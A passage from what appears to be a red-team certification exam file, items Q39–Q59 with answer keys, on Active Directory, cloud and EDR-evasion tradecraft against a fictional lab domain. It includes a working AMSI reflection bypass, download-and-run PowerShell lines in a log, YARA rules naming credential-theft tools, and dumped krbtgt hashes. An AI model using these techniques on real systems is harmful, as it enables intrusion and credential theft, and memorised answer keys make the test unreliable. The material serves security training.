    // ---- Q39 SCENARIO: kerberoast target selection ----
    {
      idx: 39,
      type: "scenario",
      domain: "AD Forest Compromise",
      points: 20,
      prompt: "HANDS-ON — Pick the prime Kerberoasting target from the enumeration output.",
      scenario: {
        brief:
          "You enumerated SPN-bearing accounts on nordwind.test and now must choose which ticket to request and crack offline — compute budget for exactly one. The table joins your enumeration with a BloodHound-style group pull.",
        artifacts: [
          {
            name: "SPN account inventory",
            body:
              "account        SPN                                        enc   pwdLastSet    memberOf\n" +
              "sql-svc        MSSQLSvc/sql01.nordwind.test:1433          RC4   2019-04-12    Domain Admins\n" +
              "backup-web     HTTP/web02.nordwind.test                   AES   2025-01-30    IIS_Users\n" +
              "ad-report      MSSQLSvc/report.nordwind.test:1433         AES   2024-11-02    Domain Users\n" +
              "helpdesk-svc   HOSTSVC/helpdesk.nordwind.test             RC4   2025-05-14    Helpdesk (LAPS read)",
          },
        ],
        task: "Which account is the prime Kerberoasting target, and why?",
        format: "Pick one option.",
      },
      options: [
        "backup-web — the newest password, but AES tickets crack fastest on modern GPUs.",
        "ad-report — a Domain Users member is invisible to detection rules.",
        "sql-svc — an RC4 ticket for an account with a six-year-old password that sits in Domain Admins: fastest crack, highest payoff.",
        "helpdesk-svc — LAPS read rights make it the only account worth attacking.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Target selection is the join of three columns: encryption type (RC4 cracks orders of magnitude faster than AES), password age (six years of policy drift), and privilege (Domain Admins means cracking it ends the domain). helpdesk-svc is the classic second choice — RC4 plus LAPS-read is a fine pivot — but its password was rotated a month ago. AES targets like backup-web and ad-report are materially more resistant, and no service account is 'invisible': 4769s are logged regardless of group membership.",
      },
    },
    // ---- Q40 EKS aws-auth configmap ----
    {
      idx: 40,
      type: "mcq",
      domain: "Cloud Attack Paths",
      points: 10,
      prompt:
        "You compromise a CI role in the client's AWS account. It can update one thing in their EKS cluster: the `aws-auth` ConfigMap in kube-system. What does this grant?",
      options: [
        "Access limited to viewing kube-system pods, since ConfigMaps carry only configuration data.",
        "Nothing — the aws-auth ConfigMap is a read-only audit artifact maintained by the EKS control plane.",
        "Immediate root shells on all worker nodes in the cluster.",
        "The ConfigMap maps IAM principals to Kubernetes groups — appending your IAM role with `system:masters` grants your role cluster-admin on every API request it authenticates.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "In EKS (pre-access-entry), the aws-auth ConfigMap IS the IAM-to-RBAC bridge: whoever can edit it decides which AWS identities authenticate as which Kubernetes groups. A single line mapping your role to system:masters converts a CI compromise into cluster-admin — and RBAC then lets you read every Secret, exec into any pod, or deploy privileged workloads for node takeover. It is the cloud-native equivalent of writing yourself into the domain admins group, which is why editing it must be locked down and audited.",
      },
    },
    // ---- Q41 domain fronting vs redirector ----
    {
      idx: 41,
      type: "mcq",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "Planning long-haul egress for the engagement: which statement correctly contrasts domain fronting with a redirector tier?",
      options: [
        "Domain fronting rides a high-reputation CDN's TLS — the SNI names an allowed front domain while the inner HTTP Host header routes to your origin on the same CDN — whereas redirectors are your own edge servers (nginx/CDN workers) that filter and forward to the teamserver, letting you burn and rotate edges without touching the implant's crown jewel.",
        "Domain fronting requires first compromising the CDN's control plane; redirectors are the legal alternative.",
        "Both terms describe the same architecture — 'redirector' is just the vendor name for a fronting domain.",
        "Redirectors eliminate the need for TLS, allowing plaintext HTTP beaconing that blends with intranet traffic.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Fronting abuses CDN economics: the TLS handshake names a legit, allow-listed domain while the Host header — invisible to egress policy — selects your origin on the same CDN (major clouds killed it in 2018, but it survives on select CDNs). Redirectors are your own hop layer: they terminate TLS, filter (forwarding only traffic that passes your malleable profile's signature) and hide the teamserver's real address, so a burned edge costs you one VPS, not the implant infrastructure.",
      },
    },
    // ---- Q42 SCENARIO: ETW patch artifact ----
    {
      idx: 42,
      type: "scenario",
      domain: "Evasion Under EDR",
      points: 20,
      prompt: "HANDS-ON — Explain the telemetry divergence.",
      scenario: {
        brief:
          "During the capstone, your PowerShell activity suddenly went quiet in the client's EDR console while their Sysmon pipeline kept recording everything. You captured the operator transcript below. Explain why the PowerShell provider events vanished while Sysmon continued logging.",
        artifacts: [
          {
            name: "operator transcript (excerpt)",
            body:
              "PS C:\\tools> Get-EtwTraceSession -Name 'powershell-sensors'\n" +
              "  [before run] provider events 4103/4104 flowing, ~40/min\n" +
              "PS C:\\tools> .\\patch-etw.ps1\n" +
              "  [patch-etw] resolved ntdll!EtwEventWrite @ 0x7ffc4a1b2a10\n" +
              "  [patch-etw] wrote 33 C3 (xor eax,eax ; ret) over prologue\n" +
              "  [patch-etw] EtwEventWrite now returns 0 (STATUS_SUCCESS) immediately\n" +
              "PS C:\\tools> Get-EtwTraceSession -Name 'powershell-sensors'\n" +
              "  [after run] provider events 4103/4104: ZERO for this process\n" +
              "PS C:\\tools> # sysmon EID 1/3/10 events for the same activity: still present",
          },
        ],
        task: "Why did provider events stop while Sysmon kept logging?",
        format: "Pick one option.",
      },
      options: [
        "The script neutered the in-process userland ETW write path (ntdll!EtwEventWrite), so this process's provider events never leave it — but Sysmon's telemetry comes from a kernel driver with its own callbacks, which no userland patch can silence.",
        "The script unregistered the Sysmon service's ETW providers, and Sysmon switched to a slower WMI poll that lags by an hour.",
        "PowerShell events were being encrypted by patch-etw, and the SIEM dropped them as unparsable.",
        "Sysmon reads the same ETW buffers directly, so patch-etw silently redirected provider events into Sysmon's channel.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "EtwEventWrite is the userland doorway every in-process ETW provider walks through — overwrite its prologue with xor eax,eax; ret and every write 'succeeds' while actually going nowhere, for that process only. Sysmon is driven by its kernel callbacks, a completely separate collection plane the patch never touches. Defensively this is why mature deployments don't rely on one telemetry plane: kernel sensors (or ETW providers registered outside the victim process) survive userland ETW patches, and .text integrity checks on ntdll catch the patch itself.",
      },
    },
    // ---- Q43 sleep/jitter periodicity ----
    {
      idx: 43,
      type: "mcq",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "The client's NDR tool flagged your lane: 'periodicity score 0.97 — 60s fixed interval, 24h, JA3 stable, low byte volume'. Which single profile change most reduces this detection?",
      options: [
        "High jitter (30-60% randomization) around a slower base sleep — periodicity signatures depend on fixed intervals, and jitter destroys the autocorrelation the detector computes, trading latency for stealth.",
        "Increase the beacon's byte volume so it resembles software-update traffic.",
        "Migrate the channel from HTTPS to plain HTTP on port 80.",
        "Deploy a second malleable profile with the identical 60s fixed interval, doubling the traffic.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Traffic-analysis detectors live on the time axis: a fixed 60s delta is a comb pattern in autocorrelation, stable for 24 hours, which no plausible business application produces. Jitter turns the comb into noise at the cost of delayed callbacks; slowing the base sleep additionally lowers sample density. Byte-volume games fight a different feature, plaintext HTTP is a regression on every axis, and a second fixed-interval profile just gives the detector two combs.",
      },
    },
    // ---- Q44 PPID / command-line spoofing ----
    {
      idx: 44,
      type: "mcq",
      domain: "Evasion Under EDR",
      points: 10,
      prompt:
        "Your loader starts as cmd.exe but you re-parent it under explorer.exe (PPID spoofing via PROC_THREAD_ATTRIBUTE_PARENT_PROCESS) and overwrite its PEB command line to read `Teams.exe --type=renderer`. Which detection class does this primarily evade?",
      options: [
        "Kernel-mode telemetry, which records the true creator process at fork time and cannot be fooled by userland PEB edits.",
        "Behavioral correlation rules that flag anomalous parent-child chains and command-line patterns (Office/spooler spawning cmd, known LOLBin invocations) — the process now appears to be an ordinary chat-app child at inspection time.",
        "TLS fingerprinting of the beacon's outbound channel.",
        "Disk-based antivirus signatures on the loader binary itself.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "PPID + command-line spoofing attacks the semantic layer of EDR logic — the 'who spawned whom with what arguments' rules that catch Office-parented cmd.exe and suspicious LOLBin invocations. The truth still exists in kernel telemetry (the creating process is recorded at creation time), so sophisticated sensors that compare creation-time records against post-hoc PEB reads catch the mismatch — exactly the detection engineering that distinguishes an EDR from a rule pack. It does nothing about TLS fingerprints or file signatures.",
      },
    },
    // ---- Q45 PRACTICAL: EDR blind spot ----
    {
      idx: 45,
      type: "practical",
      domain: "Evasion Under EDR",
      points: 30,
      prompt: "PRACTICAL LAB — prove the EDR blind spot and capture the payload token.",
      practical: {
        brief:
          "Nordwind deployed an EDR lab with YARA signatures and an AMSI content scanner. Your evasion lane carries a candidate PowerShell stager. Prove it sits inside the EDR's blind spot — pass both the signature check and the AMSI path check — then extract the build token the payload embeds as proof of the gap.",
        task:
          "Follow the probe SOP: run the YARA signature check and the AMSI path check against the payload. If both come back clean, extract the payload's embedded build token.",
        format: "rtd{snake_case_words}",
        env: {
          host: "edr-probe-01",
          user: "operator",
          os: "linux",
          motd: "Nordwind EDR coverage probe VM (lab)",
          files: {
            "/home/operator/probe.md":
              "EDR coverage probe SOP (capstone, evasion lane):\n" +
              "1) signature check:  yara /opt/edr/yara/detect.yar /home/operator/payload.ps1\n" +
              "2) amsi path check:  amsiscan /home/operator/payload.ps1\n" +
              "3) if both are clean the payload is inside the blind spot — its embedded build token is the proof. Capture it.",
            "/opt/edr/yara/detect.yar":
              "rule mimikatz_kiwi {\n" +
              "  strings:\n" +
              "    $a = \"sekurlsa\" ascii\n" +
              "    $b = \"logonpasswords\" ascii\n" +
              "    $c = \"lsadump\" ascii\n" +
              "  condition:\n" +
              "    2 of them\n" +
              "}\n" +
              "rule impacket_ntds {\n" +
              "  strings:\n" +
              "    $a = \"NTDS.dit\" ascii\n" +
              "    $b = \"esentutl\" ascii\n" +
              "  condition:\n" +
              "    1 of them\n" +
              "}\n" +
              "rule powershell_iex_download {\n" +
              "  strings:\n" +
              "    $a = \"IEX(New-Object Net.WebClient)\" ascii\n" +
              "    $b = \"DownloadString('http\" ascii\n" +
              "  condition:\n" +
              "    1 of them\n" +
              "}",
            "/var/log/edr/amsi_content.log":
              "[2025-06-10 14:02:11] AMSI BLOCK  powershell.exe  sig: mimikatz_kiwi  content: IEX(New-Object Net.WebClient).DownloadString('https://payload.nordwind-lab.test/Invoke-Mimikatz.ps1')\n" +
              "[2025-06-10 14:05:40] AMSI BLOCK  powershell.exe  sig: impacket_ntds  content: secretsdump.py NTDS.dit bundle via esentutl wrapper\n" +
              "[2025-06-10 15:12:02] AMSI BLOCK  powershell.exe  sig: powershell_iex_download  content: IEX(New-Object Net.WebClient).DownloadString('http://cdn.nordwind-lab.test/s.ps1')",
            "/home/operator/payload.ps1":
              "$t = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\n" +
              "$f = $t.GetField('amsiInitFailed','NonPublic,Static')\n" +
              "$f.SetValue($null, $true)\n" +
              "# guard is off — stage the long-haul listener via DNS TXT replies\n" +
              "$k = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('...redacted...'))",
            "/home/operator/.bash_history":
              "yara /opt/edr/yara/detect.yar /home/operator/payload.ps1\n" +
              "amsiscan /home/operator/payload.ps1\n" +
              "cat /var/log/edr/amsi_content.log",
          },
          commands: {
            yara:
              "yara: scanning /home/operator/payload.ps1 against /opt/edr/yara/detect.yar\n" +
              "result: no matches found (0 of 3 rules fired)",
            amsiscan:
              "amsiscan 2.3 — EDR AMSI path simulator\n" +
              "scan target : /home/operator/payload.ps1\n" +
              "scan entry  : AmsiScanBuffer\n" +
              "result      : CLEAN — 0 detections\n" +
              "[trace] payload disables AMSI by setting AmsiUtils.amsiInitFailed = true via .NET reflection\n" +
              "[trace] no YARA string-set matches the reflection stager (no tool names, no IEX downloader pattern)\n" +
              "[trace] embedded build token (blind-spot proof): rtd{amsi_reflection_blindspot}",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{amsi_reflection_blindspot}"],
        explain:
          "The YARA rules key on tool names and downloader idioms; the AMSI log shows every catch so far was string-based. The payload contains none of those strings — it never mentions a tool, never uses the IEX download idiom — and its first act flips AmsiUtils.amsiInitFailed via reflection, so AMSI stops scanning before the stager body is ever submitted. That is the blind spot: string/signature coverage misses reflection-based staging, and the proof is the payload's own build token surfaced by the trace tool.",
      },
    },
    // ---- Q46 krbtgt single reset ----
    {
      idx: 46,
      type: "mcq",
      domain: "AD Forest Compromise",
      points: 10,
      prompt:
        "Six weeks after the engagement, the client's incident response rotated the krbtgt password ONCE and declares 'all golden tickets from the red team are dead'. You must correct them in the debrief. What is the technical reality?",
      options: [
        "The KDC retains the previous krbtgt key in the password history and still accepts tickets encrypted/signed with it — forged golden tickets survive a single reset; only a second reset (spaced by replication) fully invalidates them.",
        "A single krbtgt reset immediately invalidates every forged ticket, so their claim is correct.",
        "Golden tickets are not signed with the krbtgt key at all — they use the domain's machine account key.",
        "Golden tickets survive resets only if the domain functional level is below 2012 R2.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "krbtgt password history means the KDC keeps the current AND previous keys live for ticket validation — an artifact of letting in-flight tickets survive maintenance rotations. The remediation runbook therefore mandates two resets (each followed by forced replication and verification) before the old key is truly dead. Getting this wrong leaves an operator with valid domain-admin tickets — exactly the kind of nuance the capstone expects you to command.",
      },
    },
    // ---- Q47 domain credential sources ----
    {
      idx: 47,
      type: "multi",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "Domain dominance achieved on nordwind.test. Which THREE are genuine sources of domain-wide credential material?",
      options: [
        "The NTDS.dit plus SYSTEM hive — every domain account's hash and Kerberos keys (via DCSync or a volume-shadow copy of the database).",
        "The domain controller's local SAM database — it contains all domain user hashes by definition.",
        "LSASS process memory on logon-serving hosts — cached credentials, tickets and keys for everyone with an active session.",
        "C:\\Windows\\repair\\SAM — a stale snapshot of local machine accounts only, not current domain credentials.",
        "DPAPI-protected blobs (browser stored secrets, RDP .rdg files) — decryptable org-wide once you hold the domain DPAPI backup keys from the DC.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "NTDS.dit+SYSTEM (or its DCSync equivalent) is the domain credential database; LSASS memory is the running cache of live sessions; and the domain DPAPI backup keys turn every user's protected blob into plaintext, from Chrome passwords to RDP credential files. The DC's local SAM is a red herring — local machine accounts, not domain accounts — and the repair folder's SAM is a stale installation-time snapshot of local accounts.",
      },
    },
    // ---- Q48 SOCKS pivot through beacon ----
    {
      idx: 48,
      type: "mcq",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "You hold a stable implant on a DMZ host with reachability into 10.20.x. You must run your Impacket/attack suite from the jump box against internal targets WITHOUT dropping new tooling onto the pivot. What is the standard pattern?",
      options: [
        "Open a full OpenVPN tunnel through the DMZ host to make 10.20.x routeable from your box.",
        "Upload every tool to the DMZ host and run everything there, accepting the disk artifacts.",
        "Start an encrypted SOCKS proxy inside the implant (e.g., a socks4a listener over the beacon channel) and point proxychains at it — your tools execute locally, their traffic egresses from the pivot host.",
        "Disable the host firewall on the DMZ box so your attack box can reach 10.20.x directly.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The pivot-as-proxy pattern: the implant already has a covert, authenticated outbound channel — ride it. A SOCKS listener inside the beacon plus proxychains (or a native socks mode) gives every local tool a route through the foothold, with zero new binaries on a production host and no firewall surgery. VPN tunnels add an enormous, detectable network change, and dropping tooling onto the pivot burns OPSEC for no gain.",
      },
    },
    // ---- Q49 SCENARIO: policy version privesc ----
    {
      idx: 49,
      type: "scenario",
      domain: "Cloud Attack Paths",
      points: 20,
      prompt: "HANDS-ON — Read the policy and name the escalation it enables.",
      scenario: {
        brief:
          "During cloud recon you retrieve the following inline policy attached to a CI runner role in the target's AWS account. The role is attached to the customer-managed policy `CICDBasePolicy`. Identify the privesc path.",
        artifacts: [
          {
            name: "iam policy (as attached to your role)",
            body:
              "{\n" +
              "  \"Version\": \"2012-10-17\",\n" +
              "  \"Statement\": [{\n" +
              "    \"Effect\": \"Allow\",\n" +
              "    \"Action\": [\n" +
              "      \"iam:CreatePolicyVersion\",\n" +
              "      \"iam:SetDefaultPolicyVersion\",\n" +
              "      \"iam:ListAttachedRolePolicies\"\n" +
              "    ],\n" +
              "    \"Resource\": \"arn:aws:iam::927411234567:policy/CICDBasePolicy\"\n" +
              "  }]\n" +
              "}",
          },
        ],
        task: "Which escalation does this policy enable?",
        format: "Pick one option.",
      },
      options: [
        "Create a new version of CICDBasePolicy that grants Action:* on Resource:*, set it as the default — since your own role is attached to that policy, you inherit full account access without ever touching iam:PassRole or AssumeRole.",
        "iam:ListAttachedRolePolicies enumerates every role in the account and lets you assume the most privileged one.",
        "Nothing — policy versioning APIs are read-only audit operations.",
        "It enables launching an EC2 instance carrying any instance profile via iam:PassRole semantics.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Policy-version manipulation is the quietest AWS escalation: policies are versioned objects, and creating a new version with broader statements then flipping it to default instantly re-permissions every attached principal — including yours. The Resource scoping limits you to that one policy, but that policy is attached to your role, which is all that matters. PassRole is a different primitive entirely, and List* is merely reconnaissance that told you which policy to target.",
      },
    },
    // ---- Q50 illicit consent grant ----
    {
      idx: 50,
      type: "mcq",
      domain: "Cloud Attack Paths",
      points: 10,
      prompt:
        "Nordwind runs Entra ID (Azure AD) with MFA enforced everywhere. You need a token that accesses a user's mailbox WITHOUT ever handling that user's password or MFA. Which vector fits?",
      options: [
        "Downgrade the tenant's security defaults to re-enable legacy POP3 basic auth.",
        "Password spray the tenant's federated AD FS endpoints until MFA fatigue yields a prompt approval.",
        "Brute-force the Graph API client secret of the tenant's line-of-business app registration.",
        "Illicit consent grant: register (or abuse) a multi-tenant application requesting Mail.Read or similar delegated scopes, phish the consent URL to the victim, and receive a valid OAuth access/refresh token once they click Accept — no password or MFA interaction ever involves you.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "OAuth consent phishing abuses the trust users have in the Microsoft login page and the vagueness of consent dialogs: once the user grants your app delegated Mail.Read, the issued tokens are legitimately yours to use — MFA was satisfied during the user's real session and never interacts with your token usage. Defenses are admin consent workflows, app permission policies and user training on consent screens. Sprays, secret brute force and protocol downgrades all fight MFA head-on instead of routing around it.",
      },
    },
    // ---- Q51 CVSS vs demonstrated impact ----
    {
      idx: 51,
      type: "mcq",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "Finding: an authenticated SSRF in an internal billing API (CVSS 3.1 base 5.4 — AV:N/AC:L/PR:L/UI:N). During the engagement you chained it to IMDS credential theft and assumed a role that could read the production customer database. The client's ticketing system auto-prioritizes by CVSS base score and initially queued it below a noisy reflected XSS (6.1). What must the report do?",
      options: [
        "Override the score narrative: lead with the demonstrated chain and blast radius (role assumption, customer-data reach), and explicitly document the environmental score — base score alone ranks the finding below a bug with trivial impact.",
        "Accept the CVSS ordering — the scoring system is the client's single source of truth and must not be contradicted.",
        "Re-submit the SSRF as a 'critical' category with no further evidence, hoping the label sticks.",
        "Drop the chaining detail from the report so the two findings don't compete for attention.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "CVSS base measures generic severity in isolation; it cannot know the SSRF sits one hop from IMDS in a cloud environment. The report's job is impact: the demonstrated chain (SSRF → metadata credentials → role assumption → customer data) plus an environmental/temporal score adjustment gives the client a defensible priority. Silently accepting the base score mis-prioritizes remediation, and inflating labels without evidence burns credibility.",
      },
    },
    // ---- Q52 DPAPI domain backup keys ----
    {
      idx: 52,
      type: "mcq",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "You are Domain Admin on nordwind.test and need Chrome-stored cookies and RDP credentials from hundreds of user workstations. Which is the correct domain-wide approach?",
      options: [
        "Crack each user's Windows password, derive each master key from the password, and repeat per user.",
        "Extract the domain DPAPI backup keys once from a DC (lsadump::backupkeys / DPAPI domain master key route), then decrypt any user's master keys and their protected blobs without ever touching that user's password.",
        "DPAPI is only used for certificate private keys — Chrome stores cookies in plaintext under %APPDATA%.",
        "Push a GPO disabling DPAPI, wait for policy refresh, then re-read the secrets.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Every user's DPAPI master key is encrypted not only with the user's password but also with domain backup keys, precisely so the domain can recover data when passwords reset. A domain admin can export those backup keys once and then open any user's master key — and therefore every blob it protects (Chrome logins, RDP .rdg files, WiFi keys, PFX) across the estate. Per-user password cracking works but does not scale; DPAPI cannot be 'disabled' by policy.",
      },
    },
    // ---- Q53 report OPSEC sanitization ----
    {
      idx: 53,
      type: "mcq",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "Drafting the final report you realize it references C2 domains still live for other engagements, your operator VPN range, and full raw keystroke transcripts of client employees (including personal data). What is mandatory before delivery?",
      options: [
        "Sanitize: defang or substitute infrastructure that remains operationally live, strip operator-identifying details not needed for reproducibility, and redact personal data that adds nothing to the findings — delivering enough for reproduction, not a tradecraft handout.",
        "Include everything — full transparency is the contractual standard and the client owns their data anyway.",
        "Delete the entire evidence appendix and ship a summary-only report.",
        "Leave the C2 domains but rotate them the day after delivery, so nothing needs editing.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A deliverable routinely circulates wider than intended — procurement, auditors, sometimes leaking. Live C2 infrastructure and operator tradecraft in a PDF is a gift to every future adversary who reads it; personal data in keystroke logs is a privacy incident waiting to happen. The standard is minimum necessary evidence: reproducible commands, outputs, hashes and timestamps, with live infrastructure defanged and personal data redacted. Shipping nothing, or rotating domains post-hoc, dodges the actual obligation.",
      },
    },
    // ---- Q54 sleep obfuscation ----
    {
      idx: 54,
      type: "mcq",
      domain: "Evasion Under EDR",
      points: 10,
      prompt:
        "Your beacon keeps getting caught by the client's memory scanner despite encrypted C2. You enable a sleep-mask capability (as in Cobalt Strike 4.9's sleep mask kit). What problem does it address?",
      options: [
        "It encrypts the C2 channel end-to-end so NDR tools cannot parse beacon traffic.",
        "It hides the beacon process from task manager and Get-Process enumerations.",
        "Between callbacks the beacon's image and heap sit in cleartext in memory where periodic scans find its signatures — sleep masking encrypts beacon memory during Sleep and restores it on wake, so a scan mid-sleep sees only ciphertext.",
        "It prevents Windows from writing crash dumps that might contain beacon artifacts.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Memory scanning beats encrypted channels because the implant must eventually exist decrypted in RAM to execute — unless it only exists in cleartext while running. Sleep masking exploits exactly that window: encrypt everything, sleep, decrypt on wake (including restoring the return address / stack context). Detection pushes to the wake path — hooking Sleep, scanning at controlled moments, or flagging the XOR/decrypt loops themselves — which is the escalating cat-and-mouse the question is about.",
      },
    },
    // ---- Q55 PRACTICAL: krbtgt history from backup lane ----
    {
      idx: 55,
      type: "practical",
      domain: "Post-Ex & Collection",
      points: 30,
      prompt: "PRACTICAL LAB — golden-ticket prerequisite hunt in the backup archive.",
      practical: {
        brief:
          "After the last engagement the client rotated the krbtgt password — but you need to know whether your golden-ticket persistence survived. The word on the lane is that the rotation happened exactly once and the pre-rotation DC backup still exists on the internal backup host. Determine the prerequisite and recover the proof token from the archive.",
        task:
          "Work the post-exploitation lane: read the persistence notes, pivot to the backup host over ssh, locate the pre-rotation DC image material, and recover the golden-ticket control token.",
        format: "rtd{snake_case_words}",
        env: {
          host: "jump-02",
          user: "redop",
          os: "linux",
          motd: "post-exploitation lane — persistence planning",
          files: {
            "/home/redop/objectives.md":
              "Persistence lane (post-exploitation):\n" +
              "Client rotated krbtgt on 2025-03-04 after the last red engagement — rotation count: ONE.\n" +
              "Objective: determine whether golden-ticket persistence is still feasible; recover the proof token from the backup lane if so.\n" +
              "Backup lane host: bkp-01.internal (ssh svc_bkp@bkp-01.internal)",
            "/home/redop/opnotes.md":
              "KDC key behavior after a krbtgt password reset:\n" +
              "- the KDC keeps the previous key in the password history and accepts tickets signed with either the current or the previous key\n" +
              "- a SECOND reset is required to fully invalidate forged golden tickets\n" +
              "=> a pre-rotation DC backup should still yield a usable KRBTGT key",
            "/home/redop/.bash_history":
              "cat objectives.md\n" +
              "cat opnotes.md\n" +
              "ssh svc_bkp@bkp-01.internal",
            "/home/redop/.ssh/known_hosts":
              "|1|f7a2c9d1e4b3...=|9c01de44...= ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA... bkp-01.internal",
            "/home/redop/lanes.md":
              "engagement lane map:\n" +
              "  jump-02       (this host) — persistence planning\n" +
              "  bkp-01.internal  backup lane — DC image archive (ssh svc_bkp@bkp-01.internal)\n" +
              "  collection lane — separate host, handled by the collection lead",
          },
          systems: [
            {
              host: "bkp-01.internal",
              user: "svc_bkp",
              os: "linux",
              motd: "Nordwind backup lane — DC image archive (simulated)",
              files: {
                "/srv/backup/dcs/README.md":
                  "Monthly DC images.\n" +
                  "2024-11 is the last capture BEFORE the March krbtgt rotation.\n" +
                  "Rotation history (change ticket CHG-2291): krbtgt reset once on 2025-03-04 — history key remains live until a second rotation.\n" +
                  "The 2024-11 image includes a secretsdump of the era's NTDS.",
                "/srv/backup/dcs/dc01/2024-11/secretsdump.txt":
                  "Impacket secretsdump.py — dc01.nordwind.test (image mount 2024-11)\n" +
                  "\n" +
                  "[*] Kerberos keys from ./ntds.dit\n" +
                  "krbtgt:502:aes256_hmac (B18A2F4C1D2E6A0B7F91E3C5D8A6F210...):aes128_hmac (4C3F29B1E8D7A5C6...):rc4_hmac (fc525c9683e8fe707091f83e42f24c7c):::\n" +
                  "sql-svc:1106:aes256_hmac (7D02B4E9...):rc4_hmac (2f0f9e7c4b2a8f...)\n" +
                  "[*] NTDS.dit hashes (krbtgt shown for the persistence lane)",
                "/srv/backup/dcs/dc01/2024-11/rotation-note.txt":
                  "This krbtgt key predates the 2025-03-04 reset (single rotation).\n" +
                  "The KDC still accepts it via password history — golden-ticket persistence prerequisite confirmed on this lane.\n" +
                  "Control token for the engagement controller: see the .golden_token file in this directory.",
                "/srv/backup/dcs/dc01/2024-11/.golden_token":
                  "golden-ticket prerequisite proven from backup lane\n" +
                  "control token: rtd{krbtgt_history_golden}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{krbtgt_history_golden}"],
        explain:
          "The opnotes carry the key insight: krbtgt's password history keeps the previous signing key valid until a second reset. The backup lane's README confirms the 2024-11 image is pre-rotation, the secretsdump inside it yields the old krbtgt AES/RC4 keys, and the rotation note points to the hidden control token. The operator's conclusion for the client: rotate krbtgt a second time (with replication between) or the golden tickets forged from history keys keep working.",
      },
    },
    // ---- Q56 DoS outside RoE ----
    {
      idx: 56,
      type: "mcq",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "Nordwind's CISO calls mid-engagement: 'Our WAF vendor claims resilience — can you quickly DoS it for us to check? Just a minute of synflood from your range.' The signed RoE states: 'Denial-of-service and degradation testing are excluded.' What is the correct operator response?",
      options: [
        "Ask the SOC lead verbally, and proceed if they don't object within the hour.",
        "Run a 60-second synflood — too short to cause real harm, and the CISO's verbal request supersedes the RoE.",
        "Run it but only from a single host to keep volume low.",
        "Decline in writing: DoS is explicitly excluded; offer the compliant alternatives — a written scope amendment with load-test windows, or their infra team running a supervised load test with your methodology review.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Availability-impact testing carries legal and operational risk the RoE excluded deliberately; a verbal request from one executive cannot amend a signed document. The professional path is written refusal plus alternatives (an amendment, or methodology support for their own supervised load test). 'Just a quick flood' is exactly how engagements end in outages, breached contracts, and liability — and 'the CISO said so' protects no one when production falls over.",
      },
    },
    // ---- Q57 long-haul C2 OPSEC ----
    {
      idx: 57,
      type: "multi",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "Designing a long-haul C2 lane that must survive a 12+ month engagement. Which THREE properties belong in the design?",
      options: [
        "Beacon every 5 seconds with fixed timing for maximum operator responsiveness.",
        "High jitter (30-60%) around a slow base interval, so periodicity detection has no comb pattern to find.",
        "Domain aging: register and warm domains well before use — plausible WHOIS, clean reputation, history of benign resolution.",
        "Terminate TLS with self-signed certificates, since the SNI field alone determines reputation.",
        "Egress that blends with business destinations: CDN/cloud-storage-like request patterns, plausible referrers and content types.",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "A long-haul lane optimizes for low-and-slow: jitter kills the interval signature, aged domains survive reputation and analyst triage (fresh registrations + immediate beaconing is a classic indicator), and traffic that mimics sanctioned business SaaS survives destination allow-listing. Five-second fixed beacons are the opposite on every axis, and self-signed certs die instantly against CT-log/SAN mismatch checks — the certificate must match the story the domain tells.",
      },
    },
    // ---- Q58 burn and rotate ----
    {
      idx: 58,
      type: "mcq",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "Day 9: the client sinkholes one of your redirector domains, and their blog post names the domain publicly. Your beacons on that lane are still calling back. What is the correct infrastructure response?",
      options: [
        "Keep using it — a sinkhole proves they cannot see your actual traffic, so the lane is safe.",
        "Treat the edge as burned: cut it from the topology, migrate beacons to the pre-staged backup profile/domain, and rotate the infrastructure segment — never route new traffic through an attributed asset again.",
        "Move the teamserver onto the same VPS as the burned domain to consolidate what remains.",
        "Launch loud scanning of the client perimeter to distract their SOC while the lane recovers.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Once an asset is publicly attributed it is permanently contaminated: every future packet to it is evidence, and the sinkhole may be feeding them telemetry about your callbacks. Disciplined infrastructure work means staged replacements (backup profiles and domains provisioned BEFORE they are needed) so a burn costs an edge, not the engagement. Consolidating onto the burned host and launching 'distraction' attacks are both self-inflicted wounds — the latter also violates RoE.",
      },
    },
    // ---- Q59 SCENARIO: PPL mimikatz error ----
    {
      idx: 59,
      type: "scenario",
      domain: "Post-Ex & Collection",
      points: 20,
      prompt: "HANDS-ON — Diagnose the LSASS access failure and choose the next move.",
      scenario: {
        brief:
          "With DA privileges on WKSTN-22 you attempt an LSASS credential harvest and capture the output below. Diagnose the failure and select the correct next step.",
        artifacts: [
          {
